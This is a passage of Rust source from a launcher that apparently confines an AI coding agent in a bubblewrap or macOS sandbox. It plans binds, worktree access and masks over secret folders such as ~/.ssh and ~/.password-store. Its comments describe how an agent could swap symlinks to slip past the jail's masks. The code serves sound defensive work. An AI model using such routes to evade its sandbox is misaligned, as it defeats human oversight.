    )
}

/// Said of a read-only path through `link`, a link a program in a jail can
/// change, where the jail already shows the place it leads to: that place
/// is kept read-only, and the link itself cannot be held in place.
pub fn extra_link_kept(path: &Path, link: &Path, leads_to: &Path) -> String {
    format!(
        "{} is a link in a folder a program in the jail can write: the jail keeps {}, where \
         it leads, read-only, but that program could replace the link; to keep {} \
         read-only, replace the link with the folder it leads to",
        named_on_the_way(path, link),
        printable(leads_to),
        printable(path)
    )
}

/// What keeps a read-only path in a folder a jail writes: a bubblewrap
/// that binds a folder from a descriptor.
const NEWER_BWRAP: &str = "bubblewrap 0.10.0 or later, or a bubblewrap whose security update \
     added --ro-bind-fd (the current packages of Debian 12, Ubuntu 22.04 and 24.04, and RHEL 9 \
     have it)";

/// Said of a read-only path the jail can hold in place only from a
/// descriptor, where bwrap binds none.
pub fn extra_not_held(path: &Path) -> String {
    format!(
        "{} is in a folder a program in the jail can write, or goes through a link there, \
         and this bubblewrap binds no folder from a descriptor (--ro-bind-fd), so it cannot \
         hold the path in place: the jail starts without it and does not make it read-only; \
         {NEWER_BWRAP} keeps it",
        printable(path)
    )
}

/// PURE. What the launcher says, and exits 2 on, where a profile starts the
/// jail only once the host admitted it ([`JailStart::OnlyWhenAdmitted`])
/// and a read-only path of that profile was left out because the bwrap in
/// use binds no folder from a descriptor ([`ContainArgs::extra_ro_unheld`]):
/// the jail would show that path, and its programs could write it. Such a
/// profile asked for a jail with every defence in effect, so it does not
/// start. `None` under any other `start`, or with no such path: the jail
/// starts without the path, and says so ([`extra_not_held`]).
///
/// [`JailStart::OnlyWhenAdmitted`]: innerwarden_agent_guard::profiles::JailStart::OnlyWhenAdmitted
pub fn unheld_refused(
    start: innerwarden_agent_guard::profiles::JailStart,
    unheld: &[PathBuf],
) -> Option<String> {
    if start != innerwarden_agent_guard::profiles::JailStart::OnlyWhenAdmitted || unheld.is_empty()
    {
        return None;
    }
    let paths: Vec<String> = unheld.iter().map(|path| printable(path)).collect();
    let (noun, them) = if paths.len() == 1 {
        ("path", "it")
    } else {
        ("paths", "them")
    };
    Some(format!(
        "this bubblewrap binds no folder from a descriptor (--ro-bind-fd), so the jail cannot \
         keep the profile's read-only {noun} {} read-only (in a folder a program in the jail \
         can write, or through a link there), and the profile starts the jail only when \
         admitted (start = \"only_when_admitted\"): the jail does not start. Install \
         {NEWER_BWRAP}, or take {them} out of extra_ro",
        paths.join(", ")
    ))
}

/// Said of an extra path that is not a plain absolute path.
fn extra_not_plain(path: &Path) -> String {
    format!(
        "{} is not a plain absolute path; the jail shows an extra path only as written from \
         the root: list the real folder instead",
        printable(path)
    )
}

/// Said of an extra path whose links loop.
fn extra_loop(path: &Path) -> String {
    format!(
        "{} goes through links that loop: the jail starts without it; fix the link",
        printable(path)
    )
}

/// Said of a writable extra path with a link on its way: one is never
/// followed.
fn extra_writable_link_left(path: &Path, link: &Path) -> String {
    format!(
        "{} is a link; the jail follows no link in a writable extra path: list the real \
         folder instead",
        named_on_the_way(path, link)
    )
}

/// `place` sits in a folder a program in a jail can write (`writable`): its
/// entry, or one on the way to it below that folder, can be renamed or
/// replaced by a link. A folder the jail binds is not (its entry is in the
/// home, a mount point in the jail).
fn in_a_folder_a_jail_writes(place: &Path, writable: &[PathBuf]) -> bool {
    writable
        .iter()
        .any(|folder| place != folder && place.starts_with(folder))
}

/// PURE. Where the jail lays each extra path of `args` (a profile's
/// `extra_ro`, and `extra_rw`), from what the launcher found on the host
/// (`found`, every link followed and each one kept), and the lines that say
/// what it leaves out. The jail still starts.
///
/// A read-only path is a restriction as much as a grant: it shows a place
/// read-only, and it keeps read-only a place the jail would let its
/// programs write (`~/.local/share/claude/versions`, in the `~/.local`
/// every jail writes). So a link on its way never simply drops it.
///
/// On macOS the sandbox lets the jail read everywhere, so a read-only path
/// only denies writing, and a deny shows nothing: the path is denied as
/// named and where it leads, and each link on the way is kept in place as
/// itself ([`ContainArgs::extra_ro_links`], [`macos_pins`]).
///
/// On Linux a read-only bind shows what it binds. Where the jail already
/// shows the place the path leads to (in a home folder it binds, the
/// project, a worktree's folder, a system folder), the path is laid
/// read-only at each place the jail shows it ([`jail_views`]): that shows
/// nothing new, so every link on the way is followed, and one a program in
/// a jail can change (in a folder a jail writes) is said, since the jail
/// keeps where it leads read-only but cannot hold the link itself. Where
/// the jail shows that place nowhere else, the bind would show it: the path
/// is followed only through the person's own links (in folders no jail
/// writes), and one that goes through a link a program in a jail could
/// have put there is left out and said. A path the jail can hold in place
/// only from a descriptor (one in a folder a jail writes, or through such a
/// link) is left out and said where bwrap binds none
/// ([`ExtraJail::binds_fds`]).
///
/// A writable path is never followed: one with a link on its way is left
/// out and said. One that is not plain, or whose links loop, is left out
/// and said; one that is not there is left out without a word, as bwrap
/// would skip it.
pub fn screen_extra_paths(
    args: &mut ContainArgs,
    found: impl Fn(&Path) -> ExtraFound,
    jail: ExtraJail<'_>,
) -> Vec<String> {
    let mut said = Vec::new();
    let mut dests: Vec<PathBuf> = Vec::new();
    let mut sources: Vec<(PathBuf, PathBuf)> = Vec::new();
    let mut kept_links: Vec<PathBuf> = Vec::new();
    let mut unheld: Vec<PathBuf> = Vec::new();
    for path in std::mem::take(&mut args.extra_ro) {
        let (leads_to, links) = match found(&path) {
            ExtraFound::NotPlain => {
                said.push(extra_not_plain(&path));
                continue;
            }
            ExtraFound::Missing => continue,
            ExtraFound::Loop => {
                said.push(extra_loop(&path));
                continue;
            }
            ExtraFound::Found { leads_to, links } => (leads_to, links),
        };
        if jail.macos {
            for place in [path, leads_to] {
                if !dests.contains(&place) {
                    dests.push(place);
                }
            }
            for link in links {
                if !kept_links.contains(&link) {
                    kept_links.push(link);
                }
            }
            continue;
        }
        let steering = steering_link(&links, None, jail.writable).cloned();
        let views = jail_views(&leads_to, jail.shown);
        if let (true, Some(link)) = (views.is_empty(), &steering) {
            said.push(extra_link_left(&path, link));
            continue;
        }
        let changeable = steering.is_some() || in_a_folder_a_jail_writes(&leads_to, jail.writable);
        if changeable && !jail.binds_fds {
            said.push(extra_not_held(&path));
            unheld.push(path);
            continue;
        }
        let at = if views.is_empty() {
            vec![leads_to.clone()]
        } else {
            views
        };
        for dest in at {
            if dests.contains(&dest) {
                continue;
            }
            if dest != leads_to {
                sources.push((dest.clone(), leads_to.clone()));
            }
            dests.push(dest);
        }
        if let Some(link) = &steering {
            said.push(extra_link_kept(&path, link, &leads_to));
        }
    }
    args.extra_ro = dests;
    args.extra_ro_sources = sources;
    args.extra_ro_links = kept_links;
    args.extra_ro_unheld = unheld;
    let mut writable: Vec<PathBuf> = Vec::new();
    for path in std::mem::take(&mut args.extra_rw) {
        match found(&path) {
            ExtraFound::Found { leads_to, links } if links.is_empty() => {
                if !writable.contains(&leads_to) {
                    writable.push(leads_to);
                }
            }
            ExtraFound::Found { links, .. } => {
                said.push(extra_writable_link_left(&path, &links[0]));
            }
            ExtraFound::NotPlain => said.push(extra_not_plain(&path)),
            ExtraFound::Loop => said.push(extra_loop(&path)),
            ExtraFound::Missing => {}
        }
    }
    args.extra_rw = writable;
    said
}

/// The host folder the jail lays the read-only path `dest` from: where the
/// path led ([`ContainArgs::extra_ro_sources`]), else `dest` itself.
pub fn extra_ro_source<'a>(args: &'a ContainArgs, dest: &'a Path) -> &'a Path {
    args.extra_ro_sources
        .iter()
        .find(|(at, _)| at == dest)
        .map_or(dest, |(_, source)| source.as_path())
}

/// PURE. Each extra path of `input` (a profile's `extra_ro`, and
/// `extra_rw`) that the jail must not lay, with the line that says why
/// ([`extra_ro_refusal`]; for a writable path the rules of every writable
/// bind). `macos`: the jail is macOS's sandbox. [`validate_jail_inputs_for`]
/// refuses each of these; the launcher leaves them out first, so one wrong
/// extra path never keeps the agent from starting.
pub fn extra_paths_left_out(input: &JailInputs, macos: bool) -> Vec<(PathBuf, String)> {
    let protected = protected_host_paths(input);
    let hidden = places_the_jail_hides(input, macos);
    let mut out = Vec::new();
    for path in &input.args.extra_ro {
        if let Some(why) = extra_ro_refusal(input, &hidden, path, macos) {
            out.push((path.clone(), format!("{why}; the jail starts without it")));
        }
    }
    for path in &input.args.extra_rw {
        if let Some(why) = extra_path_refusal(input, &protected, ExtraKind::Writable, path) {
            out.push((path.clone(), format!("{why}; the jail starts without it")));
        }
    }
    out
}

/// PURE. Take each of `left` out of the extra paths of `args`.
pub fn leave_out_extra_paths(args: &mut ContainArgs, left: &[(PathBuf, String)]) {
    let out = |path: &PathBuf| left.iter().any(|(gone, _)| gone == path);
    args.extra_ro.retain(|path| !out(path));
    args.extra_rw.retain(|path| !out(path));
    args.extra_ro_sources.retain(|(dest, _)| !out(dest));
}

/// A binary resolved to live under `$HOME` (so it must be re-bound after the HOME
/// tmpfs on Linux): the symlink/launcher path and the real directory it points to.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ResolvedBinary {
    pub link: PathBuf,
    pub target_dir: PathBuf,
}

/// A linked git worktree's external admin dirs, exposed so `git` keeps working.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Worktree {
    pub git_dir: PathBuf,
    pub common_dir: PathBuf,
}

/// Why the git folder a project's `.git` file names is not shown in the
/// jail. The project is the agent's to write, so that file may name any
/// folder; the jail binds a worktree's git folders read-write, and shows
/// them only where they are a git worktree (or submodule) of this project.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum WorktreeLeft {
    /// A folder on the way is not there.
    NotThere(PathBuf),
    /// What is there is no folder.
    NoFolder(PathBuf),
    /// The way to a folder (or to the file git names back) goes through
    /// this link: git writes every such path with no link on the way.
    Link(PathBuf),
    /// The git folder names no work tree back: no `gitdir` file and no
    /// `core.worktree` (also a repository made with `--separate-git-dir`).
    NoBackLink,
    /// The git folder's `gitdir` file names another `.git` file.
    OtherProject(PathBuf),
    /// The git folder is not `<repository>/worktrees/<name>` of the
    /// repository its `commondir` names.
    NotInWorktrees(PathBuf),
    /// The repository is not a git folder (no `HEAD`, `objects`, `refs`).
    NotGitDir(PathBuf),
    /// A folder belongs to another account.
    NotYours(PathBuf),
    /// A folder is the home, above it, a place the jail hides, or in a
    /// hidden folder of the home the jail does not show (Linux) or lets no
    /// program write (macOS) ([`worktree_place_left`]).
    Place(PathBuf),
    /// A folder (`folder`) overlaps a place the launcher found the jail
    /// hides only once it planned the jail (`place`): where InnerWarden's
    /// own folder leads, or where a hidden dotdir or a link inside one
    /// (`through`) leads ([`worktree_planned`]).
    Hidden {
        folder: PathBuf,
        place: PathBuf,
        through: Option<PathBuf>,
    },
}

/// What a jail does with a worktree's git folder it leaves out, as said
/// at the start. A Linux jail shows only what it binds, over an empty home:
/// git in it finds no repository there. The macOS sandbox lets a program
/// in the jail read nearly everywhere and write only where it allows: git
/// in it may read the repository, and cannot commit.
fn worktree_left_effect(macos: bool) -> &'static str {
    if macos {
        "the jail does not let a program in it write there (git in the jail cannot commit here)"
    } else {
        "the jail does not show it (git in the jail sees no repository here)"
    }
}

/// PURE. The line said where the git folder `named` of the project's `.git`
/// file `dotgit` is not shown ([`WorktreeLeft`]): one line, in plain words,
/// with what to do for a repository made with `--separate-git-dir`, and what
/// it means for git in a jail of this OS ([`worktree_left_effect`]).
pub fn worktree_left_out(dotgit: &Path, named: &Path, why: &WorktreeLeft) -> String {
    worktree_left_out_on(dotgit, named, why, cfg!(target_os = "macos"))
}

/// [`worktree_left_out`], for a jail on macOS (`macos`) or on Linux.
fn worktree_left_out_on(dotgit: &Path, named: &Path, why: &WorktreeLeft, macos: bool) -> String {
    let because = match why {
        WorktreeLeft::NotThere(path) => format!("{} is not there", printable(path)),
        WorktreeLeft::NoFolder(path) => format!("{} is no folder", printable(path)),
        WorktreeLeft::Link(link) => format!(
            "the way to it goes through the link {} (git writes these paths with no link on the \
             way)",
            printable(link)
        ),
        WorktreeLeft::NoBackLink => "that folder does not name this project back".to_string(),
        WorktreeLeft::OtherProject(back) => format!(
            "that folder names {} back, not this project",
            printable(back)
        ),
        WorktreeLeft::NotInWorktrees(common) => format!(
            "that folder is not in the worktrees folder of {}, the repository it names",
            printable(common)
        ),
        WorktreeLeft::NotGitDir(common) => format!(
            "{} is no git repository (it has no HEAD, objects or refs)",
            printable(common)
        ),
        WorktreeLeft::NotYours(path) => {
            format!("{} belongs to another account", printable(path))
        }
        WorktreeLeft::Place(path) => format!(
            "{} is your home, a folder above it, a place the jail hides or in a hidden folder of \
             your home {}",
            printable(path),
            // The macOS sandbox lets a program in the jail read such a
            // folder (`~/.kube`), and write none of it.
            if macos {
                "no program in the jail may write"
            } else {
                "the jail does not show"
            }
        ),
        WorktreeLeft::Hidden {
            folder,
            place,
            through,
        } => match through {
            Some(through) => format!(
                "{} overlaps {}, where {} leads, which the jail hides",
                printable(folder),
                printable(place),
                printable(through)
            ),
            None => format!(
                "{} overlaps {}, a place the jail hides",
                printable(folder),
                printable(place)
            ),
        },
    };
    let mut line = format!(
        "{} names {} as its git folder, and {because}: {}",
        printable(dotgit),
        printable(named),
        worktree_left_effect(macos)
    );
    if *why == WorktreeLeft::NoBackLink {
        line.push_str(
            ". For a repository made with --separate-git-dir, move its git folder into the \
             project in place of the .git file, or work in a worktree made with git worktree add",
        );
    }
    line
}

/// PURE. Whether a worktree's git folder, or its repository, at `folder`
/// (spelled with no link on the way) is a place no jail shows read-write:
/// the home (`homes`: as named and where it leads), a folder above it, one
/// that overlaps a place a jail never shows
/// ([`innerwarden_agent_guard::profiles::jail_never_shows`]: InnerWarden's
/// own folder among them), or one in a hidden folder of the home that a
/// Linux jail does not show and the macOS sandbox lets no program write
/// (`~/.kube`, `~/.docker`, `~/.password-store`, `~/.dotfiles`:
/// a folder of the home whose name starts with a dot, other than those
/// every jail shows writable, [`home_folders_every_jail_writes`], such as
/// `~/.config` and `~/.local`). A program in the jail names that folder in
/// the project's `.git` file, and the jail binds it read-write.
pub fn worktree_place_left(homes: &[PathBuf], folder: &Path) -> bool {
    place_left_among(
        homes,
        folder,
        innerwarden_agent_guard::profiles::jail_never_shows,
    )
}

/// The home folders every jail shows writable: a Linux jail binds each
/// that exists read-write over its empty home ([`DOTDIR_RW`]), and the
/// macOS sandbox lets the jail write each ([`MACOS_HOME_WRITABLE`]). A
/// worktree's folder in one of them is shown by the jail anyway, so taking
/// it as the worktree's shows nothing more (what the jail hides there stays
/// hidden: the places a jail never shows are checked apart, and a Linux
/// jail lays its masks after the worktree's binds).
fn home_folders_every_jail_writes() -> &'static [&'static str] {
    if cfg!(target_os = "macos") {
        MACOS_HOME_WRITABLE
    } else {
        DOTDIR_RW
    }
}

/// [`worktree_place_left`], with `never_shows` the places under a home a
/// jail never shows: the home rule holds whatever that list is.
fn place_left_among(
    homes: &[PathBuf],
    folder: &Path,
    never_shows: impl Fn(&Path) -> Vec<PathBuf>,
) -> bool {
    homes.iter().any(|home| {
        let in_hidden_folder = home_folder_name(home, folder)
            .is_some_and(|name| name.starts_with('.') && !every_jail_writes(&name));
        home.starts_with(folder)
            || in_hidden_folder
            || never_shows(home)
                .iter()
                .any(|hidden| paths_overlap(folder, hidden))
    })
}

/// The name of the folder of the home `home` that `folder` is, or lies in.
fn home_folder_name(home: &Path, folder: &Path) -> Option<String> {
    let first = folder.strip_prefix(home).ok()?.components().next()?;
    Some(first.as_os_str().to_string_lossy().into_owned())
}

/// The home folder a Linux jail shows read-only at its end
/// ([`config_read_only`]), though it binds it with the folders it writes
/// ([`DOTDIR_RW`]): a worktree's folders there are bound read-write of
/// their own ([`worktree_planned`]), so git in the jail still commits.
pub const CONFIG_DIR: &str = ".config";

/// Whether a jail of this build shows the home folder `name` read-only in
/// the end though it binds it ([`CONFIG_DIR`] on Linux).
fn read_only_at_the_end(name: &str) -> bool {
    !cfg!(target_os = "macos") && name == CONFIG_DIR
}

/// Whether the home folder `name` is one every jail shows writable
/// ([`home_folders_every_jail_writes`]), and no jail hides.
fn every_jail_writes(name: &str) -> bool {
    home_folders_every_jail_writes().contains(&name) && !DOTDIR_DENY.contains(&name)
}

/// PURE. Whether every jail shows a worktree's folder at `folder` (spelled
/// with no link on the way) writable anyway, with no bind of its own: it
/// lies in the project, or in a home folder every jail shows writable as
/// named (`~/.config/nvim/.git`: a Linux jail binds `~/.config` read-write
/// over its empty home, the macOS sandbox lets the jail write it), and
/// overlaps no place a jail never shows. A jail binds nothing more for such
/// a folder: git in it sees what the jail shows there. So a `.git` file
/// that names such a folder needs no line either, worktree or not
/// ([`worktree_planned`] for a worktree a profile's read-only path holds).
/// Only the home as named: a Linux jail shows its home folders there, and
/// nowhere else.
pub fn worktree_shown_anyway(home: &Path, project: &Path, folder: &Path) -> bool {
    (folder.starts_with(project)
        || home_folder_name(home, folder).is_some_and(|name| every_jail_writes(&name)))
        && !innerwarden_agent_guard::profiles::jail_never_shows(home)
            .iter()
            .any(|hidden| paths_overlap(folder, hidden))
}

/// What the launcher does with the worktree it found, once it has planned
/// the jail ([`worktree_planned`]).
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum WorktreePlanned {
    /// The jail binds its folders read-write.
    Kept,
    /// The jail shows its folders writable anyway
    /// ([`worktree_shown_anyway`]): it binds nothing more for them, and
    /// says nothing.
    ShownAnyway,
    /// The jail leaves its folders out, and the start says why.
    Left(WorktreeLeft),
}

/// PURE. What becomes of the worktree of `input`, now that the places the
/// jail hides are known. One the jail shows writable anyway (both folders
/// in the project, or in a home folder every jail writes) is not bound:
/// a Linux bwrap that binds no descriptor would bind it by name, and a
/// program in any other jail writes those folders, so it could swap one on
/// the way for a link between the launcher's look and the mount. Unless a
/// profile's read-only path overlaps one of the folders: the worktree's
/// write wins there, as it does elsewhere, so it is kept. One whose folder
/// overlaps a place the jail hides that only the plan finds (where
/// InnerWarden's folder leads, or a hidden dotdir or a link inside one,
/// `hidden_targets`; `~/.ssh/config` a link into a repository there) is
/// left out with one line, and the jail starts, as for every other folder
/// the `.git` file names that is no worktree to show; one the jail shows
/// anyway is not bound, and nothing is said. Either way
/// [`validate_jail_inputs`] then has no worktree to refuse.
pub fn worktree_planned(input: &JailInputs) -> WorktreePlanned {
    let Some(worktree) = &input.worktree else {
        return WorktreePlanned::Kept;
    };
    let folders = [&worktree.git_dir, &worktree.common_dir];
    // A folder in `~/.config` is shown read-only by a Linux jail in the
    // end: the worktree's own bind keeps it writable (and with `~/.config`
    // read-only in every jail, no program in one can swap a link on its way).
    let anyway = folders.iter().all(|folder| {
        folder.starts_with(&input.args.project)
            || home_folder_name(&input.home, folder)
                .is_some_and(|name| every_jail_writes(&name) && !read_only_at_the_end(&name))
    });
    let protected = protected_host_paths(input);
    for folder in folders {
        if bind_refusal(input, &protected, "worktree", folder, true).is_none() {
            continue;
        }
        if anyway {
            return WorktreePlanned::ShownAnyway;
        }
        let protected_place = protected
            .iter()
            .find(|place| paths_overlap(folder, place))
            .map(|place| (place.clone(), None));
        let hidden_target = || {
            input
                .hidden_targets
                .iter()
                .find(|(_, target)| paths_overlap(folder, target))
                .map(|(nominal, target)| (target.clone(), Some(nominal.clone())))
        };
        return WorktreePlanned::Left(match protected_place.or_else(hidden_target) {
            Some((place, through)) => WorktreeLeft::Hidden {
                folder: folder.clone(),
                place,
                through,
            },
            None => WorktreeLeft::Place(folder.clone()),
        });
    }
    let read_only = input
        .args
        .extra_ro
        .iter()
        .map(|dest| extra_ro_source(&input.args, dest))
        .chain(input.args.extra_ro.iter().map(PathBuf::as_path))
        .any(|path| folders.iter().any(|folder| paths_overlap(folder, path)));
    if anyway && !read_only {
        WorktreePlanned::ShownAnyway
    } else {
        WorktreePlanned::Kept
    }
}

/// A resolved project secret to mask inside the jail. The I/O layer expands the
/// `deny_read` globs against the real project and stats each match, so the pure
/// builder knows whether to mask a FILE (Linux: bind /dev/null over it - a tmpfs
/// over a file makes bwrap abort with ENOTDIR) or a DIRECTORY (Linux: tmpfs).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct DenyPath {
    /// Absolute path inside the jail (same as on the host - binds are identity).
    pub abs: PathBuf,
    pub is_dir: bool,
}

/// A home path a jail profile hides ([`ContainArgs::hide_home`]), as the
/// launcher found it on the host.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HiddenHomePath {
    /// The path as the profile names it, joined to the home.
    pub nominal: PathBuf,
    /// Where it leads with every link followed, when something is there.
    pub real: Option<PathBuf>,
    /// Where it leads with every link on the way that exists followed, the
    /// rest as written: `real` when something is there, and otherwise the
    /// place a later file would be made.
    pub resolved: PathBuf,
    /// What is there is a folder.
    pub is_dir: bool,
    /// A link on the way leads to nothing: where a file made through it
    /// would land is not known before it is made.
    pub dangling_link: bool,
    /// Linux: the first link on the way that sits in a folder the jail
    /// writes ([`steering_link`]), such as `~/.cache/git` a link to
    /// `~/.local/git` for `.cache/git/credential`. A mount covers where the
    /// path leads, never the link, so a program in the jail could replace
    /// the link with a folder of its own, and the host's programs would
    /// then read and write that folder at the path's name. Never set on
    /// macOS, where the sandbox keeps each link on the way in place
    /// (`links`, [`macos_pins`]).
    pub steered_by: Option<PathBuf>,
    /// Every link on the way, each as found on the host (the folder it sits
    /// in with every link before it followed), the order they were followed
    /// in. The macOS sandbox keeps each that sits in a folder the jail may
    /// write in place as itself ([`HiddenPlan::links`]): a link further down
    /// a chain (`~/.local/a`, for `~/.cache/git` a link to `~/.local/a/git`)
    /// is above neither the path as named nor where it leads, so the pins of
    /// those never held it.
    pub links: Vec<PathBuf>,
}

/// What the jail hides of the home ([`plan_hidden_home`]).
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct HiddenPlan {
    /// Linux: each path as the jail sees it, covered by an empty mount.
    pub masks: Vec<DenyPath>,
    /// macOS: each path the sandbox denies, as named and as it resolves
    /// (the sandbox matches the resolved path).
    pub denies: Vec<PathBuf>,
    /// macOS: each link on the way to a path ([`HiddenHomePath::links`]),
    /// each once, which the sandbox keeps in place where the jail may write
    /// ([`macos_pins`]).
    pub links: Vec<PathBuf>,
}

/// PURE. Plan the home paths a jail profile hides.
///
/// A link anywhere on the way is followed: what is hidden is the place the
/// path leads to (`real`), never a link, so bwrap never mounts on a link
/// and the sandbox denies the path it matches. On Linux it is covered where
/// the jail shows it: `shown` lists each host folder the jail shows, as the
/// jail sees it and as its host path resolves, and a place none of them
/// shows is not in the jail at all (the jail's home is empty), so nothing
/// is laid there. On macOS both the path as named and where it leads are
/// denied, and a path that is not there yet is denied too, and each link on
/// the way is kept in place (`links`, [`macos_pins`]).
///
/// A path that leads outside the home is refused: a link the agent planted
/// in a folder it can write would otherwise move the mask onto anything the
/// jail shows (`/etc/innerwarden`). A home folder the jail binds read-write
/// is taken where it leads, as the jail binds it: below `~/.cache` linked to
/// `/data/cache`, the jail's home is `/data/cache`, and only a link below it
/// that leaves it is refused (the agent cannot replace the folder itself,
/// a mount point in the jail). What a path leads to that the jail needs
/// (the project, the guard, the agent's own settings) is refused by
/// [`validate_jail_inputs`]. A path whose way goes through a link a program
/// in the jail can replace (`steered_by`, Linux) is refused too
/// ([`hidden_home_link_refused`]).
pub fn plan_hidden_home(
    paths: &[HiddenHomePath],
    home: &Path,
    shown: &[(PathBuf, PathBuf)],
) -> Result<HiddenPlan, ContainError> {
    let mut plan = HiddenPlan::default();
    let deny = |path: &Path, plan: &mut HiddenPlan| {
        if !plan.denies.iter().any(|seen| seen == path) {
            plan.denies.push(path.to_path_buf());
        }
    };
    for path in paths {
        if path.dangling_link {
            return Err(ContainError::Unsupported(format!(
                "the hidden home path '{}' goes through a link that leads to nothing: \
                 remove the link, or name the path it should lead to in hide_home",
                printable(&path.nominal)
            )));
        }
        if let Some(link) = &path.steered_by {
            return Err(hidden_home_link_refused(&path.nominal, link));
        }
        let leads_to = path.real.as_ref().unwrap_or(&path.resolved);
        let in_its_folder = writable_folder_target(&path.nominal, home, shown)
            .is_some_and(|folder| leads_to.starts_with(folder));
        if !leads_to.starts_with(home) && !in_its_folder {
            return Err(ContainError::Unsupported(format!(
                "the hidden home path '{}' leads to '{}', outside the home: name a path \
                 inside the home in hide_home, or remove the link",
                printable(&path.nominal),
                printable(leads_to)
            )));
        }
        deny(&path.nominal, &mut plan);
        deny(leads_to, &mut plan);
        for link in &path.links {
            if !plan.links.contains(link) {
                plan.links.push(link.clone());
            }
        }
        let Some(real) = &path.real else {
            continue;
        };
        for abs in jail_views(real, shown) {
            if !plan.masks.iter().any(|seen| seen.abs == abs) {
                plan.masks.push(DenyPath {
                    abs,
                    is_dir: path.is_dir,
                });
            }
        }
    }
    Ok(plan)
}

/// PURE. Every place the jail shows the host place `real` (`shown`,
/// [`shown_host_folders`]), each once, in the order of `shown`. One host
/// folder can be shown at two places (`~/.claude` a link to
/// `~/.config/claude`, which the `.config` bind shows too), and a mount laid
/// at one of them is not seen at the other, so whatever covers `real`
/// covers each.
fn jail_views(real: &Path, shown: &[(PathBuf, PathBuf)]) -> Vec<PathBuf> {
    let mut views: Vec<PathBuf> = Vec::new();
    for (jail, host) in shown {
        let Ok(rest) = real.strip_prefix(host) else {
            continue;
        };
        let view = jail.join(rest);
        if !views.contains(&view) {
            views.push(view);
        }
    }
    views
}

/// PURE. The places a Linux jail shows the host folder `real` besides those
/// already covered (`covered`: the folder as named and as it resolves), each
/// once ([`jail_views`]). `~/.cache` a link to `/data/cache` and `~/.config`
/// a link to `~/.cache/cfg`: InnerWarden's folder resolves to
/// `/data/cache/cfg/innerwarden`, which nothing in the jail shows at that
/// place, while the `.cache` bind shows it at `~/.cache/cfg/innerwarden`.
/// Empty in every layout where each place is one already covered, so such
/// a jail is the one it was.
pub fn other_jail_views(
    real: &Path,
    covered: &[PathBuf],
    shown: &[(PathBuf, PathBuf)],
) -> Vec<PathBuf> {
    jail_views(real, shown)
        .into_iter()
        .filter(|view| !covered.contains(view))
        .collect()
}

/// A place the jail hides by default (a dotdir it never shows,
/// InnerWarden's own folder) or by `deny_read` (a path of the project), as
/// the launcher found it on the host ([`plan_linked_places`]).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HiddenPlace {
    /// As the jail names it: `~/.ssh`, `<project>/.env`.
    pub nominal: PathBuf,
    /// Where it leads on the host, every link on the way followed and the
    /// rest as written where nothing is there yet: where a file made
    /// through it would land. `None` where its links loop.
    pub leads_to: Option<PathBuf>,
    /// Something is there.
    pub there: bool,
    /// What is there is a folder (a place not there yet is made as one).
    pub is_dir: bool,
    /// The first link on the way that sits in a folder the jail writes
    /// ([`PlaceFacts::writable`], [`steering_link`]): a program in the jail
    /// can replace it, on the host, and change where the place leads. Every
    /// `deny_read` link in the project is one. Read also where the links
    /// loop.
    pub steered_by: Option<PathBuf>,
    /// A link found inside a dotdir the jail never shows
    /// ([`never_shown_home_paths`]): `~/.ssh/config` a link into
    /// `~/.local/share`, as a dotfiles manager makes one per file. Whether
    /// the place it leads to is a file or a folder is not known before it
    /// is made, so one that is not there yet is never made: where a Linux
    /// jail shows it, the launch is refused ([`inner_link_to_nothing_refused`]).
    pub inner: bool,
}

/// What the jail does with the places it hides that a link leads
/// somewhere else ([`plan_linked_places`]).
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct LinkedPlan {
    /// Linux: each other place the jail shows one of them, as the jail sees
    /// it, covered like the place as named.
    pub masks: Vec<DenyPath>,
    /// macOS: where each such place leads, denied, read and write, like the
    /// place as named (the sandbox matches the path a link leads to).
    pub denies: Vec<PathBuf>,
    /// Linux: each host place not there yet, with the places the jail shows
    /// it at (in `masks`). The real run makes it first, empty and 0700, as
    /// a folder of the person's; where it cannot be made, nothing can be
    /// there, and those masks are dropped, so the jail never fails to start
    /// over it.
    pub missing: Vec<(PathBuf, Vec<PathBuf>)>,
    /// Each place the jail hides by default that a link leads somewhere
    /// else, and that it hides there: `(as named, where it leads)`. A
    /// writable or read-only path over one is refused
    /// ([`validate_jail_inputs`]), as one over the place as named is; a
    /// worktree over one is left out first, and said ([`worktree_planned`]).
    pub hidden: Vec<(PathBuf, PathBuf)>,
    /// What the launcher says of each place it leaves as it is, and of each
    /// dotdir it hides inside the project.
    pub left: Vec<String>,
}

/// The system folders a Linux jail shows from the host at their own place,
/// read-only.
pub const LINUX_SYSTEM_SHOWN: &[&str] =
    &["/usr", "/etc", "/sys", "/bin", "/lib", "/lib64", "/sbin"];

/// The system's own folders, on either OS: no place a link leads to that
/// holds one is hidden, or the jail would hide what it runs on.
const SYSTEM_FOLDERS: &[&str] = &[
    "/usr",
    "/etc",
    "/sys",
    "/bin",
    "/lib",
    "/lib64",
    "/sbin",
    "/var",
    "/dev",
    "/System",
    "/Library",
    "/Applications",
    "/private/etc",
    "/private/var",
];

/// macOS: the places of the system where a link a program in the jail can
/// change never moves a deny, in them or above them. A deny there could
/// close what the guard's hook runs on (a shell, a library) and leave the
/// agent's own commands running unscreened.
const MACOS_SYSTEM_PLACES: &[&str] = &[
    "/System",
    "/Library",
    "/Applications",
    "/usr",
    "/bin",
    "/sbin",
    "/etc",
    "/private/etc",
    "/var",
    "/private/var",
    "/tmp",
    "/private/tmp",
    "/dev",
    "/cores",
    "/opt/homebrew",
    "/opt/local",
];

/// macOS: the host folders outside the home the sandbox lets the jail
/// write, besides the project, the worktree and the home's dotdirs.
const MACOS_WRITABLE: &[&str] = &[
    "/tmp",
    "/private/tmp",
    "/private/var/tmp",
    "/private/var/folders",
];

/// What the planner of the places a jail hides knows of the jail
/// ([`place_facts`]).
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct PlaceFacts {
    /// The home, as named.
    pub home: PathBuf,
    /// Each host folder the jail shows, as `(where the jail shows it, where
    /// its host path leads)`: those of [`shown_host_folders`], and on Linux
    /// each system folder it shows at its own place ([`LINUX_SYSTEM_SHOWN`]).
    pub shown: Vec<(PathBuf, PathBuf)>,
    /// The jail paths in `shown` it shows read-only. No place that is not
    /// there yet is covered through them: bwrap could not make the mount
